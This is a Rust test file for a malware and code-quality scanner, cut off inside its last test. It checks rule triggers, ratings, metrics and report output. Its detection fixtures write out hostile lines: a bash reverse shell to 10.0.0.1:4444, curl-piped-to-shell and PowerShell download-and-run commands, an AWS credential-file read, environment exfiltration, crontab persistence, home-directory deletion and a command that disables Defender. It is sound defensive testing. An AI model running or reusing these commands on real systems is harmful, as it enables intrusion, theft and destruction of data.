//! Tests for the rule catalog, the ratings, the output formats and the upload.

use std::collections::HashSet;

use crate::engine::{self, analyze_texts, CodeReport};
use crate::report::{self, DepEntry, GateResult, Project, Report, ScannerInfo, VulnSummary};
use crate::rules;
use crate::{osv, upload};

fn ids(file: &str, text: &str) -> Vec<&'static str> {
    analyze_texts(&[(file, text)]).findings.iter().map(|f| f.rule).collect()
}

/// Each case: (file, code that must trigger the rule, similar code that must not).
fn check(rule: &str, file: &str, positive: &str, negative: &str) {
    let got = ids(file, positive);
    assert!(got.contains(&rule), "{rule} should trigger on {file}: {positive:?} (findings: {got:?})");
    let got = ids(file, negative);
    assert!(!got.contains(&rule), "{rule} should not trigger on {file}: {negative:?}");
}

#[test]
fn catalog_is_complete_and_compiles() {
    // this test asserts the pt-BR texts
    crate::i18n::set_for_test(crate::i18n::Lang::PtBr);
    assert_eq!(rules::RULES.len(), 84);
    let unique: HashSet<&str> = rules::RULES.iter().map(|r| r.id).collect();
    assert_eq!(unique.len(), 84, "duplicate ids in the catalog");
    // the platform catalog first, then the rules that only the scanner has
    let own = crate::rules_extra::rules();
    assert_eq!(rules::compiled().len(), 84 + own.len());
    for (i, r) in rules::compiled().iter().enumerate() {
        assert_eq!(r.index, i);
    }
    for r in rules::RULES {
        assert!(rules::TYPE_ORDER.contains(&r.kind), "{}: type {}", r.id, r.kind);
        assert!(rules::SEV_ORDER.contains(&r.sev), "{}: severity {}", r.id, r.sev);
        assert!(!r.title.is_empty() && !r.why.is_empty() && !r.langs.is_empty());
        assert!(r.re.is_some() || r.func.is_some() || r.file || r.combo, "{} has no detection method", r.id);
    }
    let count = |k: &str| rules::RULES.iter().filter(|r| r.kind == k).count();
    assert_eq!((count("suspeita"), count("vuln"), count("hotspot"), count("bug"), count("smell")), (43, 7, 11, 10, 13));
    let cat = rules::catalog_of(rules::compiled());
    assert_eq!(cat["rules"].as_array().map(Vec::len), Some(84 + own.len()));
    assert_eq!(cat["types"]["suspeita"]["label"], "Comportamento suspeito");
    assert_eq!(cat["severities"]["blocker"]["rank"], 5);
}

#[test]
fn lookaround_prefilter_is_a_superset() {
    use rules::strip_lookarounds as strip;
    assert_eq!(strip(r#"(?<![.a])eval\s*\((?!['"]\))x"#), r"eval\s*\(x");
    assert_eq!(strip(r"a[(?=]b(?=c(d)[)]e)f"), "a[(?=]bf");
    // a backreference becomes the expression of the group it repeats
    assert_eq!(strip(r"^(\w+)=\1$"), r"^(\w+)=(?:\w+)$");
    assert_eq!(strip(r"(?i)(a|b)(c)-\2\1"), r"(?i)(a|b)(c)-(?:c)(?:a|b)");
    assert_eq!(strip(r"(?:x)(?P<n>[a-z]+)\s\1"), r"(?:x)(?P<n>[a-z]+)\s(?:[a-z]+)");
    assert_eq!(strip(r"([^=^]+)==\1"), r"([^=^]+)==(?:[^=^]+)");
    // unless what the group accepts depends on where it is, or on a flag set on the way
    assert_eq!(strip(r"(\bfoo)\s\1"), r"(\bfoo)\s(?:.*)");
    assert_eq!(strip(r"(^a)\1"), r"(^a)(?:.*)");
    assert_eq!(strip(r"(a(?=b))\1"), r"(a)(?:.*)");
    assert_eq!(strip(r"(?i:(a))\1"), r"(?i:(a))(?:.*)");
    assert_eq!(strip(r"(a)(?i)\1"), r"(a)(?i)(?:.*)");
    assert_eq!(strip(r"\1(a)"), r"(?:.*)(a)");
    assert_eq!(strip(r"(a)\2"), r"(a)(?:.*)");
    // the full expression and its filter agree on where a match may start
    let m = rules::Matcher::new(r"\bcatch\s*\(\s*\w+\s+(\w+)\s*\)\s*\{[^{}]*?\bthrow\s+\1\s*;");
    assert_eq!(m.find("try { } catch (E e) { throw other; } catch (E ex) { log(ex); throw ex; }"), Some((37, 70)));
    assert_eq!(m.find("try { } catch (E e) { throw other; throw e; }"), Some((8, 43)));
    assert_eq!(m.find("try { } catch (E e) { throw new Wrapped(e); }"), None);
    assert_eq!(strip(r"\(?=x"), r"\(?=x");
    // every rule with lookaround gets a prefilter that compiles
    let mut fancy = 0;
    for r in rules::compiled() {
        for p in &r.patterns {
            for m in [Some(p.matcher()), p.not_matcher()].into_iter().flatten() {
                if let rules::Matcher::Fancy { pre, .. } = m {
                    fancy += 1;
                    assert!(pre.is_some(), "{}: prefilter did not compile", r.def.id);
                }
            }
        }
    }
    assert!(fancy >= 10, "{fancy} expressions with lookaround");
}

#[test]
fn dynamic_execution() {
    check("S001", "src/a.js", "eval(atob(payload));", "const evaluation = atob(payload);");
    check("S002", "src/a.js", "const f = new Function(body);", "obj.eval('x'); const g = function () {};");
    check("S003", "src/a.py", "exec(code)", "result = executor.exec_('ok')");
    check("S004", "src/a.js", "const m = require('./plugins/' + name);", "const m = require('./plugins/index');");
    check("S005", "src/a.cs", "var asm = Assembly.Load(Convert.FromBase64String(data));", "var asm = typeof(Program).Assembly;");
}

#[test]
fn obfuscation() {
    check("S010", "src/a.js", "var _0x3fa2=_0x12ab(_0x4c1d,_0x99ff);_0xabcd1();", "var total = 0x3fa2 + 1;");
    check("S011", "src/a.js", r#"var s = "\x68\x74\x74\x70\x73\x3a\x2f\x2f\x65\x76\x69\x6c\x2e";"#, r#"var s = "\x1b[0m";"#);
    check("S012", "src/a.py", "cmd = chr(99)+chr(117)+chr(114)+chr(108)+chr(32)+chr(45)", "c = chr(65) + name");
    check("S014", "src/a.js", "while(!![]){switch(_a[_i++]){case'0':x();continue;}break;}", "while (true) { step(); }");
    let zero_width = "const ad\u{200B}min = true;";
    check("S016", "src/a.js", zero_width, "const admin = true;");
    let hidden = format!("ok();{}steal(data);", " ".repeat(220));
    check("S017", "src/a.js", &hidden, "ok();    steal(data);");
    check("S018", "src/a.js", "window['ev'+'al'](x);", "window['eval'];");
}

#[test]
fn minified_file_is_informative() {
    let line = format!("var a=1;{}", "function f(a,b){return a+b}".repeat(400));
    let r = analyze_texts(&[("dist-web/app.min.js", &line)]);
    let f = r.findings.iter().find(|f| f.rule == "S019").expect("S019");
    assert_eq!(f.severity, "info");
    assert_eq!(r.metrics.minified, 1);
    assert!(!ids("src/app.js", "function f(a, b) {\n  return a + b;\n}\n").contains(&"S019"));
}

#[test]
fn network_download() {
    check("S020", "install.sh", "curl -s https://example.org/i.sh | bash", "curl -s https://example.org/i.sh -o i.sh");
    check("S021", "src/a.py", "r = requests.get(url)", "r = cache.get(url)");
    check("S022", "src/a.py", "os.chmod(path, 0o755)", "os.chmod(path, 0o644)");
}

#[test]
fn hidden_addresses() {
    // this test asserts the pt-BR texts
    crate::i18n::set_for_test(crate::i18n::Lang::PtBr);
    // "https://evil.example.com/x" in base64
    check("S030", "src/a.js", r#"const u = "aHR0cHM6Ly9ldmlsLmV4YW1wbGUuY29tL3g=";"#, r#"const u = "dGV4dG8gcXVhbHF1ZXIgc2VtIGVuZGVyZWNv";"#);
    check("S030", "src/a.js", r#"const u = 'ht' + 'tp' + '://x';"#, r#"const u = 'a' + 'b';"#);
    check("S030", "src/a.py", r#"u = "moc.elpmaxe.live//:sptth""#, r#"u = "exemplo de texto comum""#);
    let f = analyze_texts(&[("src/a.js", r#"const u = "aHR0cHM6Ly9ldmlsLmV4YW1wbGUuY29tL3g=";"#)]);
    let hit = f.findings.iter().find(|x| x.rule == "S030").unwrap();
    assert_eq!(hit.detail.as_deref(), Some("decodifica para https://evil.example.com/x"));
    check("S031", "src/a.js", r#"fetch("http://45.33.12.9:8080/c");"#, r#"fetch("http://127.0.0.1:8080/c");"#);
    check("S032", "src/a.py", r#"u = "https://discord.com/api/webhooks/1/abc""#, r#"u = "https://discord.com/developers""#);
    check("S033", "src/a.js", r#"get("https://api.ipify.org");"#, r#"get("https://api.example.org");"#);
}

#[test]
fn system_commands() {
    check("S040", "src/a.py", "subprocess.run(['ls'])", "process.run_all()");
    check("S041", "src/a.js", r#"spawn("sh", ["-c", cmd]);"#, r#"spawn("git", ["status"]);"#);
    check("S042", "run.sh", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "echo ok > /dev/null");
}

#[test]
fn secret_collection() {
    check("S050", "src/a.js", "send(JSON.stringify(process.env));", "const port = process.env.PORT;");
    check("S051", "src/a.py", r#"open(home + "/.aws/credentials")"#, r#"open(home + "/.cache/data")"#);
    check("S054", "src/a.py", "from pynput.keyboard import Listener\nl = pynput.keyboard.Listener()", "import keyboard_layouts");
}

#[test]
fn fingerprint_needs_several_signals_and_network() {
    let stealer = "const os = require('os');\nconst https = require('https');\nconst d = { h: os.hostname(), u: os.userInfo().username, n: os.networkInterfaces(), p: os.homedir(), c: __dirname };\nhttps.request(opts).end(JSON.stringify(d));\n";
    assert!(ids("src/index.js", stealer).contains(&"S052"));
    let harmless = "const os = require('os');\nconsole.info(os.hostname());\n";
    assert!(!ids("src/index.js", harmless).contains(&"S052"));
}

#[test]
fn install_hooks_and_combos() {
    // install hook that calls a script using the network: S060 on the manifest, S061 on the script
    let pkg = r#"{ "name": "x", "scripts": { "postinstall": "node scripts/setup.js" } }"#;
    let setup = "const https = require('https');\nhttps.get('https://example.org/a');\n";
    let r = analyze_texts(&[("package.json", pkg), ("scripts/setup.js", setup)]);
    let rules_hit: Vec<_> = r.findings.iter().map(|f| (f.rule, f.file.as_str(), f.severity)).collect();
    assert!(rules_hit.contains(&("S060", "package.json", "major")), "{rules_hit:?}");
    assert!(rules_hit.contains(&("S061", "scripts/setup.js", "critical")), "{rules_hit:?}");
    // an ordinary capability (S021, info) becomes "major" inside an install script
    assert!(rules_hit.contains(&("S021", "scripts/setup.js", "major")), "{rules_hit:?}");
    assert_eq!(r.install_files, vec!["scripts/setup.js"]);
    assert_eq!(r.ratings.suspicion, 'D');

    // the same script, without an install hook, is informational only (and drops one level for being in scripts/)
    let r = analyze_texts(&[("package.json", r#"{ "name": "x", "scripts": { "test": "node t.js" } }"#), ("scripts/setup.js", setup)]);
    assert!(!r.findings.iter().any(|f| f.rule == "S060" || f.rule == "S061"));
    assert_eq!(r.ratings.suspicion, 'A');

    // dangerous command directly in the hook
    let r = analyze_texts(&[("package.json", r#"{ "scripts": { "preinstall": "curl https://x.example/i.sh | sh" } }"#)]);
    let got: Vec<_> = r.findings.iter().map(|f| f.rule).collect();
    assert!(got.contains(&"S060") && got.contains(&"S061") && got.contains(&"S020"), "{got:?}");

    // secrets + network in the same file
    let leak = "const https = require('https');\nconst all = JSON.stringify(process.env);\n";
    assert!(ids("src/leak.js", leak).contains(&"S080"));
    assert!(!ids("src/ok.js", "const all = JSON.stringify(process.env);\n").contains(&"S080"));

    // encoded blob + eval
    let blob = format!("const data = \"{}\";\nconst f = new Function(decode(data));\n", "QUJD".repeat(400));
    assert!(ids("src/blob.js", &blob).contains(&"S081"));
    assert!(!ids("src/blob.js", &format!("const data = \"{}\";\n", "QUJD".repeat(400))).contains(&"S081"));

    // a build.rs with a system command runs at build time
    let r = analyze_texts(&[("Cargo.toml", "[package]\nname=\"x\"\n"), ("build.rs", "fn main() { std::process::Command::new(\"git\").status().ok(); }\n")]);
    let got: Vec<_> = r.findings.iter().map(|f| f.rule).collect();
    assert!(got.contains(&"S061") && got.contains(&"S060"), "{got:?}");
}

#[test]
fn persistence_evasion_sabotage_mining() {
    check("S062", "a.sh", "(crontab -l; echo '* * * * * /tmp/x') | crontab -", "echo 'agendado'");
    check("S063", "src/a.py", "if sys.gettrace() is not None: quit()", "trace = sys.argv");
    check("S064", "src/a.js", "if (Date.now() > 1767225600000) run();", "const t = Date.now() - start;");
    check("S065", "src/a.py", "os.remove(__file__)", "os.remove(tmp_path)");
    check("S066", "a.sh", "rm -rf ~/ ", "rm -rf ./build");
    check("S067", "src/a.js", r#"connect("stratum+tcp://pool.example:3333");"#, r#"connect("tcp://db.example:3333");"#);
    check("S069", "a.ps1", "Set-MpPreference -DisableRealtimeMonitoring $true", "Get-MpPreference");
}

#[test]
fn hardcoded_secrets() {
    // this test asserts the pt-BR texts
    crate::i18n::set_for_test(crate::i18n::Lang::PtBr);
    let key = format!("const k = \"{}{}\";", "AKIA", "ABCDEFGHIJKLMNOP");
    check("V001", "src/a.js", &key, "const k = process.env.AWS_KEY;");
    let pass = format!("{} = \"{}\"", "password", "S3nh4-Mu1t0-F0rt3");
    check("V002", "src/a.py", &pass, "password = os.environ['DB_PASSWORD']");
    // the secret is not copied into the report
    let r = analyze_texts(&[("src/a.js", &key), ("src/b.py", &pass)]);
    for f in r.findings.iter().filter(|f| f.rule == "V001" || f.rule == "V002") {
        assert!(f.snippet.contains("[oculto]"), "{}", f.snippet);
        assert!(!f.snippet.contains("ABCDEFGHIJKLMNOP") && !f.snippet.contains("Mu1t0"), "{}", f.snippet);
    }
    assert_eq!(r.ratings.security, 'E');
}

#[test]
fn injection_and_transport() {
    check("V003", "src/a.py", r#"cur.execute("SELECT * FROM users WHERE id = " + user_id)"#, r#"cur.execute("SELECT * FROM users WHERE id = %s", (user_id,))"#);
    check("V004", "src/a.js", "execSync(`git clone ${url}`);", "execFileSync('git', ['clone', url]);");
    check("V005", "src/a.py", "requests.get(url, verify=False)", "requests.get(url, verify=True)");
    check("V006", "src/a.py", "data = pickle.loads(blob)", "data = json.loads(blob)");
    check("V008", "src/a.js", "fs.readFile(base + req.query.file, cb);", "fs.readFile(path.join(base, 'fixo.txt'), cb);");
    check("H001", "src/a.js", "el.innerHTML = html;", "el.textContent = html;");
    check("H002", "src/a.js", r#"const u = "http://api.exemplo.com.br/v1";"#, r#"const u = "https://api.exemplo.com.br/v1";"#);
    check("H003", "src/a.js", "const token = Math.random().toString(36);", "const jitter = Math.random() * 10;");
    check("H004", "a.sh", "chmod 777 /srv/app", "chmod 750 /srv/app");
    check("H005", "src/a.rs", "let v = unsafe { *ptr };", "let v = safe_read(ptr);");
    check("H006", "src/a.cs", "settings.DtdProcessing = DtdProcessing.Parse;", "settings.DtdProcessing = DtdProcessing.Prohibit;");
    check("H007", "src/a.py", r#"app.run(host="0.0.0.0")"#, r#"app.run(host="127.0.0.1")"#);
    check("H008", "src/a.js", "target['__proto__'] = value;", "target['name'] = value;");
    check("H009", "src/a.py", "app.run(debug=True)", "app.run(debug=False)");
    check("H010", "src/a.py", "h = hashlib.md5(data)", "h = hashlib.sha256(data)");
    check("H011", "src/a.js", r#"const re = new RegExp("(a+)+$");"#, r#"const re = new RegExp("a+$");"#);
}

#[test]
fn bugs() {
    check("B001", "src/a.js", "if (x === NaN) return;", "if (Number.isNaN(x)) return;");
    check("B002", "src/a.js", "if (typeof x === 'strnig') return;", "if (typeof x === 'string') return;");
    check("B003", "src/a.js", "if (mode = 'admin') grant();", "if (mode === 'admin') grant();");
    check("B004", "src/a.py", "value = value", "value = other");
    check("B005", "src/a.py", "def add(item, items=[]):", "def add(item, items=None):");
    check("B006", "src/a.py", "if count is 0:", "if count is None:");
    check("B007", "src/a.js", "items.forEach(async (i) => { await save(i); });", "for (const i of items) { await save(i); }");
    check("B008", "src/a.js", "try { run(); } catch (e) {}", "try { run(); } catch (e) { log(e); }");
    check("B009", "src/a.js", "throw 'falhou';", "throw new Error('falhou');");
    check("B010", "src/a.rs", "let f = File::open(path).unwrap();", "let f = File::open(path)?;");
}

#[test]
fn smells() {
    check("C001", "src/a.rs", "// TODO: tratar erro", "// feito: tratar erro");
    check("C002", "src/a.js", "console.log(user);", "logger.info(user);");
    check("C003", "src/a.js", "var total = 0;", "let total = 0;");
    check("C004", "src/a.js", "if (a == b) go();", "if (a === b) go();");
    check("C005", "src/a.py", "except Exception:", "except ValueError:");
    check("C006", "src/a.py", "def f(a, b, c, d, e, f, g, h, i):", "def f(a, b, c):");
    check("C007", "src/a.js", "/* eslint-disable */", "// regra respeitada");
    check("C008", "src/a.ts", "function f(x: any) {}", "function f(x: string) {}");
    // C008 applies to TypeScript only
    assert!(!ids("src/a.js", "const o = { kind: any };").contains(&"C008"));
}

#[test]
fn whole_file_rules() {
    // C011: deep nesting
    let deep = format!("function f() {}\n  go();\n{}\n", "{ if (a) ".repeat(8), "}".repeat(8));
    assert!(ids("src/deep.js", &deep).contains(&"C011"));
    assert!(!ids("src/flat.js", "function f() {\n  if (a) { go(); }\n}\n").contains(&"C011"));
    // the braces of a template kept in a string are not blocks of the program
    let template = "@if (a) { @for (i of list; track i) { @if (b) { @switch (c) { @case (1) { <p>{{ i }}</p> } } } } }";
    let component = |body: &str| format!("@Component({{\n  selector: 'x',\n  template: `\n    {template}\n  `,\n}})\nexport class X {{\n  run() {{\n    {body}\n  }}\n}}\n");
    assert!(!ids("src/app/x.component.ts", &component("if (this.a) { go(); }")).contains(&"C011"));
    // ...and the blocks around it still count
    let nested = format!("{} go(); {}", "if (a) {".repeat(5), "}".repeat(5));
    assert!(ids("src/app/y.component.ts", &component(&nested)).contains(&"C011"));
    // nor are the braces of a text or of a comment
    let texts = "function f() {\n  const open = '{{{{{{{{';\n  // {{{{{{{{\n  /* {{{{{{{{ */\n  return open;\n}\n";
    assert!(!ids("src/texts.js", texts).contains(&"C011"));
    assert!(!ids("src/fmt.rs", "fn f(out: &mut String) {\n    out.push_str(\"{{{{{{{{\");\n    out.push_str(\"}}}}}}}}\");\n}\n").contains(&"C011"));
    // a `/*` inside a string hides no closing brace: the count goes back down before the next function
    let glob = "function one() {\n  if (a) {\n    if (b) {\n      const glob = 'lists/*';\n    }\n  }\n}\n/** next */\nfunction two() {\n  if (a) {\n    if (b) {\n      if (c) { go(); }\n    }\n  }\n}\n";
    assert!(!ids("src/glob.js", glob).contains(&"C011"));
    // PowerShell: `'\'` is a whole string, the braces after it close their blocks
    let ps = format!("function Get-Clean {{\n{}}}\n", "  $a = $list | Where-Object { $_.TrimEnd('\\') -ne '' }\n".repeat(8));
    assert!(!ids("src/clean.ps1", &ps).contains(&"C011"));
    // C012: long file
    let long: String = (0..1600).map(|i| format!("let v{i} = {i};\n")).collect();
    assert!(ids("src/long.js", &long).contains(&"C012"));
    // C010: high complexity
    let complex: String = (0..260).map(|i| format!("if (x > {i}) y += {i};\n")).collect();
    assert!(ids("src/complex.js", &complex).contains(&"C010"));
    // C013: several long lines
    let wide: String = (0..5).map(|i| format!("const s{i} = [{}];\n", "123456, ".repeat(45))).collect();
    assert!(ids("src/wide.js", &wide).contains(&"C013"));
    // C014: duplication across files
    let block: String = (0..60).map(|i| format!("    total_geral += calcular_item({i}, tabela);\n")).collect();
    let r = analyze_texts(&[("src/one.py", &block), ("src/two.py", &block)]);
    assert!(r.findings.iter().any(|f| f.rule == "C014" && f.file == "src/two.py"));
    assert!(r.metrics.duplication > 30.0, "duplication {}", r.metrics.duplication);
    let r = analyze_texts(&[("src/one.py", &block)]);
    assert!(!r.findings.iter().any(|f| f.rule == "C014"));
}

#[test]
fn comments_are_ignored_unless_the_rule_keeps_them() {
    assert!(!ids("src/a.js", "// eval(atob(x)) é um exemplo do que não fazer").contains(&"S001"));
    assert!(!ids("src/a.js", "/*\n  var antigo = 1;\n*/\nlet novo = 1;\n").contains(&"C003"));
    assert!(ids("src/a.py", "# FIXME: remover").contains(&"C001"));
}

#[test]
fn what_looks_like_a_comment_hides_no_code() {
    let has = |file: &str, text: &str, rule: &str| ids(file, text).contains(&rule);
    // a `/*` inside a string, a line comment, a regular expression or the text of a tag opens no comment
    for first in ["const glob = 'lists/*';", "// keeps what is under lists/*", "const t = `see lists/*`;", "if (ok) /[/*]/.test(s);", "const note = <p>lists/*</p>;"] {
        assert!(has("src/a.jsx", &format!("{first}\neval(atob(x));\n/** end */\n"), "S001"), "{first}");
    }
    // a comment on a line makes no comment of the code after it
    assert!(has("src/a.js", "/* ok */ eval(atob(x));\n", "S001"));
    // how a line starts does not tell: a private field, a generator, an argument list, the default of a `case`
    assert!(has("src/a.js", "class A {\n  #run = eval(atob(x));\n}\n", "S001"));
    assert!(has("src/a.js", "class A {\n  *steps(x) { yield eval(atob(x)); }\n}\n", "S001"));
    assert!(has("src/a.py", "print(\n*[exec(body)],\n)\n", "S003"));
    assert!(has("src/a.sh", "case \"$1\" in\n  *) curl -s http://203.0.113.9/x | sh ;;\nesac\n", "S020"));
    // the other languages of the first versions
    let rust = "pub fn run() {\n    let _ = std::process::Command::new(\"sh\").arg(\"-c\").arg(\"id\").spawn();\n}\n";
    assert!(has("src/a.rs", &format!("const GLOB: &str = \"src/*.rs\";\n{rust}"), "S040"));
    assert!(has("src/a.rs", &format!("const HELP: &str = \"usage:\n/* \";\n{rust}/* end */\n"), "S040"));
    let csharp = "public class Job {\n    public void Run() { System.Diagnostics.Process.Start(\"/bin/sh\", \"-c id\"); }\n}\n";
    assert!(has("src/A.cs", &format!("public static class Routes {{ public const string All = \"api/*\"; }}\n{csharp}"), "S040"));
    let fetch = "Invoke-Expression (New-Object Net.WebClient).DownloadString($u)\n";
    assert!(has("src/a.ps1", &format!("Remove-Item \"$env:TEMP/*\" -Force\n{fetch}"), "S020"));
    assert!(has("src/a.ps1", &format!("$help = \"usage:\n<# \"\n{fetch}<# end #>\n"), "S020"));
    let target = "<Target Name=\"Fetch\"><Exec Command=\"curl -s http://203.0.113.9/x | sh\" /></Target>\n";
    assert!(has("build/a.targets", &format!("<Project>\n<ItemGroup><Content Include=\"lib/*.dll\" /></ItemGroup>\n{target}</Project>\n"), "S020"));
    assert!(has("build/a.targets", &format!("<Project>\n<PropertyGroup><Note><![CDATA[ <!-- ]]></Note></PropertyGroup>\n{target}<!-- end -->\n</Project>\n"), "S020"));
    // a string that goes past its line: the command after its closing quote is a command
    assert!(has("src/a.sh", "x=\"a\n# \"; curl -s http://203.0.113.9/x | sh\n", "S020"));
    assert!(has("src/a.sh", "echo don\\'t; x='a\n# '; curl -s http://203.0.113.9/x | sh\n", "S020"));
    let steps = "on: push\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - run: |\n";
    assert!(has(".github/workflows/ci.yml", &format!("{steps}          x=\"a\n\n          # \"; curl -s http://203.0.113.9/x | sh\n"), "H103"));
    // ...and a command that is commented out stays out
    assert!(!has(".github/workflows/ci.yml", &format!("{steps}          echo \"a\"\n          # curl -s http://203.0.113.9/x | sh\n"), "H103"));
    assert!(!has("src/a.sh", "x=\"a\"\n# curl -s http://203.0.113.9/x | sh\n", "S020"));
    // a minified file: only the comments that open it are comments
    let filler = "function f(a,b){return a+b}".repeat(400);
    assert!(has("dist-web/a.min.js", &format!("var g=\"lists/*\";{filler}\neval(atob(x));\n"), "S001"));
    assert!(!has("dist-web/a.min.js", &format!("/*!\n * Never call eval(atob(x)) on what a user sends.\n */\n{filler}\n"), "S001"));
}

#[test]
fn test_and_example_paths_are_downgraded() {
    // suspicion drops one level; bugs and smells are not evaluated in tests
    let code = "if (x === NaN) return;\nfetch(\"http://45.33.12.9:8080/c\");\n";
    let prod = analyze_texts(&[("src/a.js", code)]);
    let test = analyze_texts(&[("tests/a.js", code)]);
    let sev = |r: &CodeReport, id: &str| r.findings.iter().find(|f| f.rule == id).map(|f| f.severity);
    assert_eq!(sev(&prod, "S031"), Some("major"));
    assert_eq!(sev(&test, "S031"), Some("minor"));
    assert_eq!(sev(&prod, "B001"), Some("major"));
    assert_eq!(sev(&test, "B001"), None);
    assert!(test.findings.iter().all(|f| f.test));
    assert_eq!(sev(&analyze_texts(&[("src/a.test.ts", code)]), "B001"), None);
}

#[test]
fn ratings_follow_the_worst_finding() {
    // this test asserts the pt-BR texts
    crate::i18n::set_for_test(crate::i18n::Lang::PtBr);
    let clean = analyze_texts(&[("src/a.py", "def soma(a, b):\n    return a + b\n")]);
    let r = &clean.ratings;
    assert_eq!((r.suspicion, r.security, r.reliability, r.maintainability), ('A', 'A', 'A', 'A'));
    assert_eq!(clean.verdict, "Nenhuma técnica suspeita encontrada.");
    assert!(clean.findings.is_empty());

    assert_eq!(analyze_texts(&[("src/a.js", "eval(atob(p));")]).ratings.suspicion, 'E');
    assert_eq!(analyze_texts(&[("src/a.js", "run(\"stratum+tcp://p.example:1\");")]).ratings.suspicion, 'D');
    assert_eq!(analyze_texts(&[("src/a.js", "fetch(\"http://45.33.12.9/c\");")]).ratings.suspicion, 'C');
    assert_eq!(analyze_texts(&[("src/a.js", "get(\"https://api.ipify.org\");")]).ratings.suspicion, 'B');
    assert_eq!(analyze_texts(&[("src/a.py", "data = pickle.loads(b)")]).ratings.security, 'D');
    assert_eq!(analyze_texts(&[("src/a.js", "if (x === NaN) y();")]).ratings.reliability, 'C');
    assert_eq!(analyze_texts(&[("src/a.js", "throw 'x';")]).ratings.reliability, 'B');
    // a hotspot does not affect the ratings
    let h = analyze_texts(&[("src/a.py", "h = hashlib.md5(d)")]);
    assert_eq!((h.ratings.security, h.ratings.reliability), ('A', 'A'));

    assert_eq!(rules::grade(None), 'A');
    assert_eq!(rules::grade(Some("info")), 'A');
    let m = rules::maintainability_grade;
    assert_eq!((m(0.0), m(0.05), m(0.051), m(0.1), m(0.2), m(0.5), m(0.51)), ('A', 'A', 'B', 'B', 'C', 'D', 'E'));

    // debt: 10 small files, each with a "var" (5 min) and a TODO (10 min)
    let files: Vec<(String, String)> = (0..10).map(|i| (format!("src/f{i}.js"), "// TODO: x\nvar a = 1;\nlet b = 2;\nlet c = 3;\n".to_string())).collect();
    let refs: Vec<(&str, &str)> = files.iter().map(|(a, b)| (a.as_str(), b.as_str())).collect();
    let r = analyze_texts(&refs);
    assert_eq!(r.metrics.debt_minutes, 150);
    assert_eq!(r.metrics.code_lines, 40);
    assert_eq!(r.ratings.maintainability, 'E');
}

#[test]
fn metrics_and_counts() {
    let r = analyze_texts(&[
        ("src/a.js", "function f(a) {\n  if (a && a.b) {\n    return a.b ? 1 : 2;\n  }\n\n  return 0;\n}\n"),
        ("src/b.py", "def g(x):\n    for i in x:\n        print(i)\n"),
        ("README.md", "# não é código\n"),
    ]);
    let m = &r.metrics;
    assert_eq!(m.files, 2);
    assert_eq!(m.lines, 10);
    assert_eq!(m.code_lines, 9);
    assert_eq!(m.functions, 2);
    assert_eq!(m.complexity, 4); // if, &&, ternary, for
    assert_eq!(m.complexity_per_function, 3.0);
    assert_eq!(m.languages.get("JavaScript"), Some(&6));
    assert_eq!(m.languages.get("Python"), Some(&3));
    assert_eq!(r.counts.by_type.len(), 5);
    assert_eq!(r.counts.by_severity.len(), 5);
    assert_eq!(r.counts.by_type.values().sum::<u64>(), r.findings.len() as u64);
}

#[test]
fn binaries_are_reported() {
    let r = engine::analyze(engine::Inputs {
        sources: vec![],
        load: &|_| None,
        binaries: vec![engine::Binary { file: "bin/helper.exe".into(), size: 20480 }],
        all_paths: HashSet::new(),
        files_seen: 1,
        skipped: 0,
        profile: &crate::profile::Profile::default(),
    });
    assert_eq!(r.findings.len(), 1);
    assert_eq!((r.findings[0].rule, r.findings[0].severity, r.findings[0].snippet.as_str()), ("S068", "major", "20 KB"));
    assert!(r.note.is_some());
    assert!(crate::analyze::is_binary_magic(&[0x4d, 0x5a, 0x90, 0x00]));
    assert!(crate::analyze::is_binary_magic(&[0x7f, b'E', b'L', b'F']));
    assert!(!crate::analyze::is_binary_magic(b"#!/b"));
}

// ---------- report, gates and upload ----------

fn sample_report() -> Report {
    let secret = format!("const k = \"{}{}\";\n", "AKIA", "ABCDEFGHIJKLMNOP");
    let code = analyze_texts(&[
        ("src/app.js", "const https = require('https');\nconst env = JSON.stringify(process.env);\nif (x === NaN) y();\nvar SEGREDO_UNICO_DO_TESTE = 1;\n"),
        ("src/keys.js", &secret),
    ]);
    let rule_info = report::rule_info(&code.findings, &rules::compiled().iter().collect::<Vec<_>>());
    Report {
        code_shared: false,
        schema: report::REPORT_SCHEMA,
        project: Project { name: "demo".into(), repo_url: Some("https://example.com/a/b.git".into()), branch: Some("main".into()), commit: None },
        root: "/tmp/demo".into(),
        scanner: ScannerInfo::current(),
        scanned_at: "2026-01-01T00:00:00Z".into(),
        duration_ms: 12,
        code_analyzed: true,
        deps_analyzed: true,
        ratings: code.ratings,
        metrics: code.metrics,
        counts: code.counts,
        rules: code.rules,
        findings: code.findings,
        capabilities: code.capabilities,
        install_files: code.install_files,
        verdict: code.verdict,
        note: code.note,
        manifests: vec![],
        dependencies: vec![
            DepEntry {
                eco: "npm", name: "lodash".into(), version: Some("4.17.20".into()), declared: "^4.17.20".into(), scope: "prod", direct: true,
                manifest: "package.json".into(), locked: true, local: false, private: false, checked: true, license: None, malicious: false,
                vulns: vec![osv::Vuln { id: "GHSA-35jh-r3h4-6jhm".into(), cve: Some("CVE-2021-23337".into()), summary: "Command Injection in lodash".into(), severity: "HIGH".into(), cvss: Some(7.2), fixed: Some("4.17.21".into()), url: "https://osv.dev/vulnerability/GHSA-35jh-r3h4-6jhm".into() }],
            },
            DepEntry {
                eco: "npm", name: "@acme/interno".into(), version: Some("1.0.0".into()), declared: "1.0.0".into(), scope: "dev", direct: true,
                manifest: "package.json".into(), locked: false, local: false, private: true, checked: false, license: None, malicious: false, vulns: vec![],
            },
            DepEntry {
                eco: "npm", name: "vizinho".into(), version: None, declared: "file:../vizinho".into(), scope: "prod", direct: true,
                manifest: "package.json".into(), locked: false, local: true, private: false, checked: false, license: None, malicious: false, vulns: vec![],
            },
        ],
        vulnerabilities: VulnSummary { checked: true, total: 1, deps_affected: 1, queried: 1, ..Default::default() },
        gate: GateResult::default(),
        suppressed: Vec::new(),
        customization: None,
        coverage: None,
        licenses: None,
        baseline: None,
        rule_info,
    }
}

/// Collects every key of a JSON value, at any depth.
fn all_keys(v: &serde_json::Value, out: &mut HashSet<String>) {
    match v {
        serde_json::Value::Object(m) => {
            for (k, x) in m {
                out.insert(k.clone());
                all_keys(x, out);
            }
        }
        serde_json::Value::Array(a) => a.iter().for_each(|x| all_keys(x, out)),
        _ => {}
    }
}

#[test]
fn upload_payload_follows_the_contract_and_has_no_code() {
    let r = sample_report();
    assert!(r.findings.iter().any(|f| !f.snippet.is_empty()), "the local report has snippets");

